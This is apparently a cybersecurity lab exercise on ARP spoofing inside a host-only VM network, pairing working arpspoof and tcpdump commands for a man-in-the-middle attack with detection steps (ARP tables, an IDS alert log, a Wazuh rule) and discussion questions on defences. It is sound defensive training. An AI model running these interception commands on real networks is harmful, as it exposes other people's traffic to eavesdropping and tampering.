# Exercise 6 — ARP spoofing (man-in-the-middle)

**Goal:** perform and detect a man-in-the-middle attack on the local network.
**MITRE:** T1557.002 ARP Cache Poisoning
**VMs:** wazuh, ubuntu-victim (running Mini IDS — exercise 1), win-victim, kali

## Background

ARP answers "who has IP X?" with a MAC address, and every host believes any answer — there is no
authentication. Kali tells the Windows VM "I am 192.168.56.20" and tells the Ubuntu VM "I am
192.168.56.30"; traffic between them now flows through Kali.

## Attack (from Kali)

```bash
sudo sysctl -w net.ipv4.ip_forward=1          # forward traffic so the victims do not notice
sudo apt install -y dsniff                    # contains arpspoof
sudo arpspoof -i eth1 -t 192.168.56.30 -r 192.168.56.20
```
(`eth1` = Kali's host-only interface; check with `ip a`.)

In another Kali terminal, watch the stolen traffic: `sudo tcpdump -i eth1 host 192.168.56.30 and not arp`

## Detect

- Windows VM: `arp -a` — 192.168.56.20 and 192.168.56.40 now have the **same MAC**.
- Ubuntu victim: `ip neigh` — same thing for 192.168.56.30.
- Mini IDS: `tail /var/log/mini-ids/alerts.jsonl` → `arp_spoof` alerts.
- Wazuh: `rule.id: 100103`.

Stop the attack with Ctrl+C (arpspoof restores the original mappings).

## Questions

1. Why did Mini IDS detect it? Which field changed and from what to what?
2. Why does the Mini IDS detector keep the *first* MAC it saw for an IP? What happens if the
   attacker is already spoofing when the IDS starts?
3. How do enterprise networks prevent this? (Dynamic ARP Inspection, DHCP snooping, 802.1X)
4. Which protocols would still protect the stolen traffic? (TLS/HTTPS, SSH) — and which would not?
